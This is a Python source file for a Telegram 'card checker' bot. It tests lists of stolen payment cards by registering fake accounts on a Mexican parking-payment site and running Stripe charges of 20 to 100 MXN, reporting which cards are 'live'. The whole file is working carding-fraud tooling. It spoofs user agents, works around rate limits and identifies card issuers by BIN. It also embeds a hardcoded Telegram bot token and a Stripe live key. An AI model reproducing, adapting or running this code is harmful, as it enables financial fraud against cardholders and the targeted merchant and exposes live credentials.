import json
import logging
import os
import random
import re
import string
import time
import traceback
import urllib.parse

import requests
import telebot

BOT_TOKEN = os.getenv(
    "BOT_TOKEN", "8683769348:AAHfqc_ZRJj_tfALTGt3uMBDoiZeuoYK-OY"
).strip()

DOMAIN = "https://park.inde.com.mx"
STRIPE_API_BASE = "https://api.stripe.com/v1"
STRIPE_PK_DEFAULT = os.getenv(
    "STRIPE_PK",
    "pk_live_51RHyHUG8QJFMX2nwSlgBFRkQqgq3L4nESnN8TnPkhZFxdfo1zCPkzTCk7JYQE9qEW2xkBnaq3e7CaHNTOsHL9QhB00RTlU6Kpr",
).strip()

MAX_INTENTOS_POR_TARJETA = 1
RATE_LIMIT_EXTRA_SEG = 15
MIN_RATE_LIMIT_WAIT = 68

logging.basicConfig(
    level=logging.INFO, format="%(asctime)s - %(levelname)s - %(message)s"
)
logger = logging.getLogger(__name__)

BIN_PREFIXES = {
    "557910": "BANCO SANTANDER MEXICO DEBIT 🇲🇽",
    "520416": "BANCO SANTANDER MEXICO 🇲🇽",
    "415231": "BBVA MEXICO DEBIT 🇲🇽",
    "491566": "BBVA MEXICO CREDIT 🇲🇽",
    "526794": "BANORTE MEXICO 🇲🇽",
    "476696": "BANORTE MEXICO 🇲🇽",
    "549113": "CITIBANAMEX MEXICO 🇲🇽",
    "402762": "CITIBANAMEX MEXICO 🇲🇽",
    "518534": "SCOTIABANK MEXICO 🇲🇽",
    "449854": "HSBC MEXICO 🇲🇽",
    "521052": "NU MEXICO CREDIT 🇲🇽",
    "530691": "NU MEXICO CREDIT 🇲🇽",
    "557907": "SPIN BY OXXO DEBIT 🇲🇽",
}

_UA_POOL = [
    "Mozilla/5.0 (Android 14; Mobile; rv:164.0) Gecko/164.0 Firefox/164.0",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Linux; Android 13; SM-A536B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Mobile Safari/537.36",
]


def detectar_banco_por_bin(tarjeta_raw):
    digitos = re.sub(r"\D", "", str(tarjeta_raw or ""))
    if len(digitos) < 6:
        return "BANCO NO IDENTIFICADO 🇲🇽"
    for longitud in (8, 6):
        prefijo = digitos[:longitud]
        if prefijo in BIN_PREFIXES:
            return BIN_PREFIXES[prefijo]
    if digitos.startswith("4"):
        return "VISA CARD 🇲🇽"
    if digitos[:2] in ("51", "52", "53", "54", "55") or (
        len(digitos) >= 4 and 2221 <= int(digitos[:4]) <= 2720
    ):
        return "MASTERCARD 🇲🇽"
    if digitos.startswith(("34", "37")):
        return "AMERICAN EXPRESS 🇲🇽"
    return "BANCO NO IDENTIFICADO 🇲🇽"


def calcular_espera_429(texto_respuesta):
    match = re.search(r"(\d+)\s*seg", str(texto_respuesta or ""), flags=re.IGNORECASE)
    base = int(match.group(1)) if match else 0
    return max(MIN_RATE_LIMIT_WAIT, base + RATE_LIMIT_EXTRA_SEG)


def _fresh_xsrf(session):
    raw = session.cookies.get("XSRF-TOKEN", "")
    return urllib.parse.unquote(raw) if raw else ""


def _base_headers(session, ua, referer=DOMAIN, inertia=False, inertia_version=None):
    h = {
        "User-Agent": ua,
        "Accept": "text/html, application/xhtml+xml" if inertia else "application/json, text/plain, */*",
        "X-Requested-With": "XMLHttpRequest",
        "Referer": referer,
    }
    xsrf = _fresh_xsrf(session)
    if xsrf:
        h["X-XSRF-TOKEN"] = xsrf
    if inertia:
        h["X-Inertia"] = "true"
        if inertia_version:
            h["X-Inertia-Version"] = inertia_version
    return h


def _limpiar_msg(texto):
    limpio = re.sub(r"\s*\(?https?://\S+\)?", "", str(texto or ""))
    limpio = re.sub(r"\s+", " ", limpio).strip(" .;")
    return limpio


def _extraer_mensaje_real(texto_o_json):
    if isinstance(texto_o_json, dict):
        for key in ("message", "error", "detail", "status_message"):
            val = texto_o_json.get(key)
            if isinstance(val, str) and val.strip():
                limpio = _limpiar_msg(val)
                if limpio.lower() not in ("park inde", "redirecting...", "ok", "csrf token mismatch."):
                    return limpio[:160]
        errs = texto_o_json.get("errors")
        if isinstance(errs, dict) and errs:
            partes = []
            for k, v in list(errs.items())[:3]:
                if isinstance(v, list) and v:
                    partes.append(f"{k}: {_limpiar_msg(v[0])[:60]}")
                else:
                    partes.append(f"{k}: {_limpiar_msg(v)[:60]}")
            return " | ".join(partes)[:160]
        return ""

    raw = str(texto_o_json or "").strip()
    if not raw:
        return ""
    if raw.startswith("{"):
        try:
            return _extraer_mensaje_real(json.loads(raw))
        except Exception:
            pass

    sin_tags = re.sub(r"<script[^>]*>.*?</script>", " ", raw, flags=re.IGNORECASE | re.DOTALL)
    sin_tags = re.sub(r"<style[^>]*>.*?</style>", " ", sin_tags, flags=re.IGNORECASE | re.DOTALL)
    sin_tags = re.sub(r"<[^>]+>", " ", sin_tags)
    limpio = re.sub(r"\s+", " ", sin_tags).strip()

    for patron in (
        r"(card was declined[^.;\n]{0,80})",
        r"(your card[^.;\n]{0,90})",
        r"(declin\w*[^.;\n]{0,90})",
        r"(rechaz\w*[^.;\n]{0,90})",
        r"(insufficient funds[^.;\n]{0,80})",
        r"(fondos insuficientes[^.;\n]{0,80})",
        r"(invalid card[^.;\n]{0,80})",
        r"(tarjeta invalida[^.;\n]{0,80})",
        r"(expired card[^.;\n]{0,80})",
        r"(incorrect cvc[^.;\n]{0,80})",
        r"(payment failed[^.;\n]{0,80})",
        r"(cargo fallido[^.;\n]{0,80})",
    ):
        m = re.search(patron, limpio, flags=re.IGNORECASE)
        if m:
            txt = _limpiar_msg(m.group(1))
            if txt and txt.lower() != "park inde":
                return txt[:160]

    return ""


def _seguir_y_capturar(session, resp, ua, referer):
    loc = resp.headers.get("Location", "")
    final_url = resp.url
    body_text = resp.text or ""
    status_final = resp.status_code

    hops = 0
    cur_resp = resp
    while cur_resp.status_code in (301, 302, 303, 307, 308) and hops < 4:
        next_loc = cur_resp.headers.get("Location")
        if not next_loc:
            break
        target_url = urllib.parse.urljoin(cur_resp.url, next_loc)
        hops += 1
        try:
            cur_resp = session.get(
                target_url,
                headers={
                    "User-Agent": ua,
                    "Accept": "application/json, text/html, */*",
                    "Referer": referer,
                },
                allow_redirects=False,
                timeout=20,
            )
            status_final = cur_resp.status_code
            final_url = cur_resp.url
            body_text = cur_resp.text or ""
        except Exception:
            break

    mensaje = _extraer_mensaje_real(body_text)
    return {
        "initial_status": resp.status_code,
        "location": loc,
        "final_status": status_final,
        "final_url": final_url,
        "mensaje": mensaje,
        "body": body_text,
    }


class ParkingRunner:
    def __init__(self, domain=DOMAIN, stripe_pk=STRIPE_PK_DEFAULT, timeout=25):
        self.domain = domain.rstrip("/")
        self.stripe_pk = stripe_pk
        self.timeout = timeout

    def _gen_usuario(self):
        sufijo = "".join(
            random.choice(string.ascii_lowercase + string.digits)
            for _ in range(9)
        )
        return {
            "name": f"Usuario Test {random.randint(100, 999)}",
            "email": f"user_{sufijo}@gmail.com",
            "password": "TestPass123!",
        }

    def _crear_payment_method_stripe(self, pk, carta, mes, ano, cvv, usuario):
        num_limpio = re.sub(r"\D", "", str(carta or ""))
        exp_month = str(int(str(mes or "1").strip()))
        ano_str = re.sub(r"\D", "", str(ano or ""))
        exp_year = f"20{ano_str[-2:]}" if len(ano_str) == 2 else ano_str[:4]
        cvc_limpio = str(cvv or "").strip()

        form_data = {
            "type": "card",
            "card[number]": num_limpio,
            "card[exp_month]": exp_month,
            "card[exp_year]": exp_year,
            "card[cvc]": cvc_limpio,
            "billing_details[name]": usuario["name"],
            "billing_details[email]": usuario["email"],
            "key": pk,
        }
        headers = {
            "Content-Type": "application/x-www-form-urlencoded",
            "Accept": "application/json",
            "Origin": self.domain,
            "Referer": f"{self.domain}/payment-method/create",
            "User-Agent": _UA_POOL[0],
        }
        r = requests.post(
            f"{STRIPE_API_BASE}/payment_methods",
            data=form_data,
            headers=headers,
            timeout=self.timeout,
        )
        return r.status_code, r.json() if r.content else {}

    def _leer_inertia_y_wallet(self, session, ua):
        inertia_version = None
        wallet_id = None
        balance = 0.0
        pm_id = None

        try:
            r_bal_page = session.get(
                f"{self.domain}/balance",
                headers={"User-Agent": ua, "Referer": f"{self.domain}/balance"},
                timeout=20,
            )
            html = r_bal_page.text or ""
            m_dp = re.search(r'data-page="([^"]+)"', html)
            if m_dp:
                page_json = json.loads(urllib.parse.html.unescape(m_dp.group(1)))
                inertia_version = page_json.get("version")
                props = page_json.get("props") or {}
                wallet_obj = props.get("wallet") or {}
                if isinstance(wallet_obj, dict):
                    wallet_id = wallet_obj.get("id")
                    if wallet_obj.get("balance") is not None:
                        try:
                            balance = float(str(wallet_obj.get("balance")).replace("$", "").replace(",", ""))
                        except Exception:
                            pass
            if not inertia_version:
                m_ver = re.search(r'"version"\s*:\s*"([a-f0-9]{16,64})"', html)
                if m_ver:
                    inertia_version = m_ver.group(1)
            if not wallet_id:
                m_wid = re.search(r'"wallet_id"\s*:\s*(\d+)', html)
                if m_wid:
                    wallet_id = int(m_wid.group(1))
        except Exception as ex:
            logger.debug("Error leyendo /balance inertia props: %s", ex)

        try:
            r_w = session.get(
                f"{self.domain}/api/wallet",
                headers=_base_headers(session, ua, f"{self.domain}/balance", inertia=False),
                timeout=20,
            )
            if r_w.status_code == 200 and r_w.text.strip().startswith("{"):
                parsed = r_w.json()
                wd = parsed.get("data") if isinstance(parsed, dict) and isinstance(parsed.get("data"), dict) else (parsed if isinstance(parsed, dict) else {})
                if wd.get("id") and not wallet_id:
                    wallet_id = wd.get("id")
                if wd.get("wallet_id") and not wallet_id:
                    wallet_id = wd.get("wallet_id")
                for k in ("balance", "current_balance", "available_balance"):
                    if wd.get(k) is not None:
                        try:
                            balance = float(str(wd.get(k)).replace("$", "").replace(",", ""))
                            break
                        except Exception:
                            pass
        except Exception as ex:
            logger.debug("Error leyendo /api/wallet: %s", ex)

        try:
            r_pm = session.get(
                f"{self.domain}/payment-methods",
                headers=_base_headers(session, ua, f"{self.domain}/balance", inertia=False),
                timeout=20,
            )
            if r_pm.status_code == 200 and r_pm.text.strip().startswith("{"):
                pjson = r_pm.json()
                items = pjson.get("data") if isinstance(pjson, dict) else pjson
                if isinstance(items, list) and items:
                    def_item = next((x for x in items if isinstance(x, dict) and x.get("default")), None)
                    chosen = def_item or items[-1]
                    if isinstance(chosen, dict) and chosen.get("id"):
                        pm_id = str(chosen["id"])
        except Exception as ex:
            logger.debug("Error leyendo /payment-methods: %s", ex)

        return balance, pm_id, wallet_id, inertia_version

    def procesar_tarjeta(
        self, carta, mes, ano, cvv, amount=50, modo="charge"
    ):
        banco = detectar_banco_por_bin(carta)
        ini = time.time()
        session = requests.Session()
        ua = random.choice(_UA_POOL)
        intentos = 0
        num_limpio = re.sub(r"\D", "", str(carta or ""))
        tag = f"[parking:{num_limpio[-4:] if num_limpio else '????'}]"

        try:
            try:
                session.get(self.domain, headers={"User-Agent": ua}, timeout=15)
            except Exception:
                pass

            usuario = self._gen_usuario()

            # 1. REGISTER
            reg_payload = {
                "name": usuario["name"],
                "email": usuario["email"],
                "password": usuario["password"],
                "password_confirmation": usuario["password"],
                "terms": "on",
            }
            try:
                r_reg = session.post(
                    f"{self.domain}/register",
                    data=reg_payload,
                    headers=_base_headers(session, ua, f"{self.domain}/register", inertia=False),
                    timeout=30,
                )
                logger.info("%s /register -> status=%s", tag, r_reg.status_code)
            except Exception as e:
                logger.warning("%s register error: %s\n%s", tag, e, traceback.format_exc())

            # 2. LOGIN
            try:
                session.get(f"{self.domain}/login", headers={"User-Agent": ua}, timeout=15)
                r_login = session.post(
                    f"{self.domain}/login",
                    data={
                        "email": usuario["email"],
                        "password": usuario["password"],
                        "rememberMe": "on",
                    },
                    headers=_base_headers(session, ua, f"{self.domain}/login", inertia=False),
                    timeout=30,
                )
                logger.info("%s /login -> status=%s", tag, r_login.status_code)
            except Exception as e:
                logger.warning("%s login error: %s", tag, e)

            pk = self.stripe_pk
            try:
                r_create_pm = session.get(
                    f"{self.domain}/payment-method/create",
                    headers={"User-Agent": ua, "Referer": f"{self.domain}/balance"},
                    timeout=20,
                )
                m_pk = re.search(r"(pk_(?:live|test)_[A-Za-z0-9]+)", r_create_pm.text or "")
                if m_pk:
                    pk = m_pk.group(1)
            except Exception:
                pass

            if not pk:
                return {
                    "estado_oper": "failed",
                    "mensaje_servicio": "sin acreditar saldo",
                    "tiempo_real_duran": f"{time.time() - ini:05.2f}",
                    "monto": amount,
                    "modo": modo,
                    "banco": banco,
                    "intentos_usados": MAX_INTENTOS_POR_TARJETA,
                }

            bal_antes, _, wallet_id, inertia_ver = self._leer_inertia_y_wallet(session, ua)

            # 3. Crear PaymentMethod en Stripe y asociarlo en POST /payment-method
            st_pm, pm_data = self._crear_payment_method_stripe(
                pk, num_limpio, mes, ano, cvv, usuario
            )
            if st_pm != 200 or not isinstance(pm_data, dict) or not pm_data.get("id"):
                err_obj = pm_data.get("error") if isinstance(pm_data, dict) else {}
                err_msg = _limpiar_msg(
                    (err_obj or {}).get("message")
                    or (err_obj or {}).get("decline_code")
                    or "Tarjeta rechazada por pasarela"
                )
                es_rechazo = isinstance(err_obj, dict) and err_obj.get("type") in (
                    "card_error",
                )
                return {
                    "estado_oper": "declined" if es_rechazo else "failed",
                    "mensaje_servicio": (err_msg or "sin acreditar saldo")[:150],
                    "tiempo_real_duran": f"{time.time() - ini:05.2f}",
                    "monto": amount,
                    "modo": modo,
                    "banco": banco,
                    "intentos_usados": MAX_INTENTOS_POR_TARJETA,
                }

            stripe_pm_id = pm_data["id"]

            r_pm_post = session.post(
                f"{self.domain}/payment-method",
                json={
                    "payment_method_id": stripe_pm_id,
                    "default_payment_method": True,
                },
                allow_redirects=False,
                headers=_base_headers(
                    session,
                    ua,
                    f"{self.domain}/payment-method/create",
                    inertia=True,
                    inertia_version=inertia_ver,
                ),
                timeout=30,
            )
            pm_info = _seguir_y_capturar(
                session, r_pm_post, ua, f"{self.domain}/payment-method/create"
            )
            bal_post_pm, pm_id_confirmado, wallet_id_2, inertia_ver_2 = self._leer_inertia_y_wallet(
                session, ua
            )
            if wallet_id_2:
                wallet_id = wallet_id_2
            if inertia_ver_2:
                inertia_ver = inertia_ver_2

            pmid_final = pm_id_confirmado or stripe_pm_id
            logger.info(
                "%s POST /payment-method -> st=%s loc=%s pm=%s msg=%s",
                tag,
                pm_info["initial_status"],
                pm_info["location"] or "-",
                pmid_final,
                pm_info["mensaje"] or "-",
            )

            if modo == "auth" or int(amount or 0) == 0:
                asociado_ok = pm_info["initial_status"] in (200, 201, 302) and bool(pmid_final)
                return {
                    "estado_oper": "auth_live" if asociado_ok else "declined",
                    "mensaje_servicio": (
                        f"Método asociado ({pmid_final})"
                        if asociado_ok
                        else (pm_info["mensaje"] or "sin acreditar saldo")
                    )[:150],
                    "tiempo_real_duran": f"{time.time() - ini:05.2f}",
                    "monto": 0,
                    "modo": "auth",
                    "banco": banco,
                    "intentos_usados": MAX_INTENTOS_POR_TARJETA,
                }

            # 4. CHARGE via POST /balance
            charge_payload = {
                "amount": int(amount),
                "payment_method_id": pmid_final,
            }
            if wallet_id is not None:
                charge_payload["wallet_id"] = wallet_id

            while True:
                intentos += 1
                r_charge = session.post(
                    f"{self.domain}/balance",
                    json=charge_payload,
                    allow_redirects=False,
                    headers=_base_headers(
                        session,
                        ua,
                        f"{self.domain}/balance",
                        inertia=True,
                        inertia_version=inertia_ver,
                    ),
                    timeout=60,
                )
                ch_info = _seguir_y_capturar(
                    session, r_charge, ua, f"{self.domain}/balance"
                )
                logger.info(
                    "%s POST /balance -> st=%s loc=%s msg=%s",
                    tag,
                    ch_info["initial_status"],
                    ch_info["location"] or "-",
                    ch_info["mensaje"] or "-",
                )

                if ch_info["initial_status"] == 429 and intentos <= 2:
                    espera = calcular_espera_429(ch_info["body"])
                    logger.warning("%s HTTP 429 en /balance; esperando %ss...", tag, espera)
                    time.sleep(espera)
                    continue

                break

            bal_despues, _, _, _ = self._leer_inertia_y_wallet(session, ua)
            delta_bal = bal_despues - max(bal_antes, bal_post_pm)
            msg_real = _limpiar_msg(ch_info["mensaje"])
            msg_lower = msg_real.lower()

            if (
                bal_despues >= float(amount)
                or delta_bal >= float(amount) - 0.01
                or any(w in msg_lower for w in ("success", "exitoso", "succeeded", "aprobado"))
            ):
                return {
                    "estado_oper": "charged_live",
                    "mensaje_servicio": (
                        msg_real or f"Cargo confirmado ${amount} MXN"
                    )[:150],
                    "tiempo_real_duran": f"{time.time() - ini:05.2f}",
                    "monto": amount,
                    "modo": modo,
                    "banco": banco,
                    "intentos_usados": intentos,
                }

            if ch_info["initial_status"] == 422 or any(
                w in msg_lower
                for w in (
                    "declin",
                    "rechaz",
                    "insufficient",
                    "fondos",
                    "invalid",
                    "expired",
                    "incorrect",
                )
            ):
                return {
                    "estado_oper": "declined",
                    "mensaje_servicio": (msg_real or "sin acreditar saldo")[:150],
                    "tiempo_real_duran": f"{time.time() - ini:05.2f}",
                    "monto": amount,
                    "modo": modo,
                    "banco": banco,
                    "intentos_usados": intentos,
                }

            motivo_real = msg_real if msg_real else "sin acreditar saldo"
            return {
                "estado_oper": "failed",
                "mensaje_servicio": str(motivo_real)[:150],
                "tiempo_real_duran": f"{time.time() - ini:05.2f}",
                "monto": amount,
                "modo": modo,
                "banco": banco,
                "intentos_usados": intentos,
            }

        except Exception as ex:
            logger.exception("%s Error en intento HTTP Parking", tag)
            return {
                "estado_oper": "failed",
                "mensaje_servicio": "sin acreditar saldo",
                "tiempo_real_duran": f"{time.time() - ini:05.2f}",
                "monto": amount,
                "modo": modo,
                "banco": banco,
                "intentos_usados": max(intentos, MAX_INTENTOS_POR_TARJETA),
            }
        finally:
            session.close()

    def iter_tarjetas(self, txt_cuerpo_raw, amount=50, modo="charge"):
        lineas = [
            l.strip() for l in (txt_cuerpo_raw or "").splitlines() if l.strip()
        ]
        for linea in lineas:
            partes = linea.split("|") if "|" in linea else linea.split(",")
            if len(partes) < 4:
                continue
            num, mes, ano, cvc = [p.strip() for p in partes[:4]]
            res = self.procesar_tarjeta(
                num,
                mes,
                ano,
                cvc,
                amount=amount,
                modo=modo,
            )
            res["origLine"] = linea
            yield res


user_selected_action = {}
runner = ParkingRunner(domain=DOMAIN, stripe_pk=STRIPE_PK_DEFAULT)
app_telebot = telebot.TeleBot(BOT_TOKEN)


def construir_salida_grafica(detalles, etiqueta_origen):
    modo = detalles.get("modo", "charge")
    estado = detalles.get("estado_oper", "failed")
    if estado == "charged_live":
        emoji = "🟢"
        status_text = "LIVE CHARGED"
        estado_label = "CHARGED LIVE"
    elif estado == "auth_live":
        emoji = "🟡"
        status_text = "AUTH / METHOD OK"
        estado_label = "AUTH LIVE"
    elif estado == "declined":
        emoji = "🔴"
        status_text = "CARD DECLINED"
        estado_label = "DECLINED"
    else:
        emoji = "🔴"
        status_text = "AUTH FAILED" if modo == "auth" else "CHARGE FAILED"
        estado_label = "FAILED"

    importe_txt = f"${detalles.get('monto', 50)} MXN"
    banco = detalles.get("banco") or detectar_banco_por_bin(etiqueta_origen)
    msg = str(detalles.get("mensaje_servicio", "")).replace('"', "")
    tiempo = detalles.get("tiempo_real_duran", "00.00")
    intentos = detalles.get("intentos_usados", MAX_INTENTOS_POR_TARJETA)

    return f"""{emoji} TRANSACCIÓN · {status_text}
━━━━━━━━━━━━━━━━━━━━━━

💳 Tarjeta: {etiqueta_origen}
💰 Importe: {importe_txt}
🏦 Banco: {banco}
🌐 Gateway: PARKING (STRIPE · {intentos} intento{"s" if intentos != 1 else ""})
⏰ Tiempo: {tiempo} s
📡 Estado: {estado_label}
📇 Respuesta: {msg}

━━━━━━━━━━━━━━━━━━━━━━
   🗯 G.T.A THE FATHERBOT 🗯"""


@app_telebot.message_handler(commands=["start"])
def saludar_inicio(message):
    markup = telebot.types.ReplyKeyboardMarkup(
        resize_keyboard=True, row_width=2
    )
    markup.add(
        telebot.types.KeyboardButton("🅿️ Parking $20 MXN"),
        telebot.types.KeyboardButton("🅿️ Parking $50 MXN"),
        telebot.types.KeyboardButton("🅿️ Parking $100 MXN"),
        telebot.types.KeyboardButton("🔑 Auth / Asociar ($0)"),
    )
    app_telebot.reply_to(
        message,
        (
            "Parking Runner (1 intento por tarjeta)\n"
            "Comandos: /park [monto] | /auth\n"
            "O selecciona una opción:"
        ),
        reply_markup=markup,
    )


@app_telebot.message_handler(commands=["park"])
def comando_park(message):
    partes = (message.text or "").split()
    monto = 50
    if len(partes) >= 2:
        try:
            val = int(float(partes[1]))
            if val > 0:
                monto = val
        except ValueError:
            pass
    user_selected_action[message.chat.id] = ("charge", monto)
    app_telebot.send_message(
        message.chat.id,
        f"Mándame el archivo .txt o texto con tarjetas para PARKING (modo=charge, monto=${monto} MXN, 1 intento por tarjeta).",
    )


@app_telebot.message_handler(commands=["auth"])
def comando_auth(message):
    user_selected_action[message.chat.id] = ("auth", 0)
    app_telebot.send_message(
        message.chat.id,
        "Mándame el archivo .txt o texto con tarjetas para PARKING (modo=auth, $0 MXN, 1 intento por tarjeta).",
    )


@app_telebot.message_handler(
    func=lambda m: m.text
    in [
        "🅿️ Parking $20 MXN",
        "🅿️ Parking $50 MXN",
        "🅿️ Parking $100 MXN",
        "🔑 Auth / Asociar ($0)",
    ]
)
def manejar_botones(message):
    mapa = {
        "🅿️ Parking $20 MXN": ("charge", 20),
        "🅿️ Parking $50 MXN": ("charge", 50),
        "🅿️ Parking $100 MXN": ("charge", 100),
        "🔑 Auth / Asociar ($0)": ("auth", 0),
    }
    modo, amount = mapa[message.text]
    user_selected_action[message.chat.id] = (modo, amount)
    app_telebot.send_message(
        message.chat.id,
        f"Mándame el archivo .txt o texto con tarjetas para PARKING (modo={modo}, monto=${amount} MXN, 1 intento por tarjeta).",
    )


def ejecutar_lote(message, contenido, modo, amount):
    lineas = [l for l in (contenido or "").splitlines() if l.strip()]
    app_telebot.send_message(
        message.chat.id,
        f"Procesando {len(lineas)} tarjetas en PARKING (${amount} MXN · 1 intento por tarjeta)... ⚡",
    )
    for res in runner.iter_tarjetas(contenido, amount=amount, modo=modo):
        try:
            app_telebot.send_message(
                message.chat.id,
                construir_salida_grafica(res, res.get("origLine", "")),
            )
        except Exception as exc:
            logger.warning("No se pudo enviar resultado al chat: %s", exc)


@app_telebot.message_handler(content_types=["document"])
def manejar_doc(message):
    try:
        doc = message.document
        if not doc:
            return
        file_info = app_telebot.get_file(doc.file_id)
        file_bytes = app_telebot.download_file(file_info.file_path)
        if isinstance(file_bytes, bytes):
            contenido = file_bytes.decode("utf-8", errors="ignore")
            if not contenido.strip():
                contenido = file_bytes.decode("latin-1", errors="ignore")
        else:
            contenido = str(file_bytes or "")

        if not contenido.strip():
            app_telebot.send_message(
                message.chat.id,
                "El archivo enviado está vacío o no contiene texto legible.",
            )
            return

        modo, amount = user_selected_action.pop(
            message.chat.id, ("charge", 50)
        )
        ejecutar_lote(message, contenido, modo, amount)
    except Exception as exc:
        logger.exception("Error procesando documento en Telegram: %s", exc)
        try:
            app_telebot.send_message(
                message.chat.id,
                "No se pudo leer el archivo.",
            )
        except Exception:
            pass


@app_telebot.message_handler(content_types=["text"], func=lambda m: bool(m.text))
def manejar_texto(message):
    if message.chat.id not in user_selected_action:
        return
    modo, amount = user_selected_action.pop(message.chat.id)
    ejecutar_lote(message, message.text, modo, amount)


if __name__ == "__main__":
    while True:
        try:
            app_telebot.remove_webhook()
        except Exception as exc:
            logger.warning("No se pudo limpiar webhook al iniciar: %s", exc)

        try:
            app_telebot.polling(none_stop=True, interval=0, timeout=20)
        except Exception as exc:
            err_str = str(exc)
            logger.error("Error en polling de Telegram: %s", err_str)
            if "409" in err_str or "Conflict" in err_str:
                time.sleep(15)
            else:
                time.sleep(5)
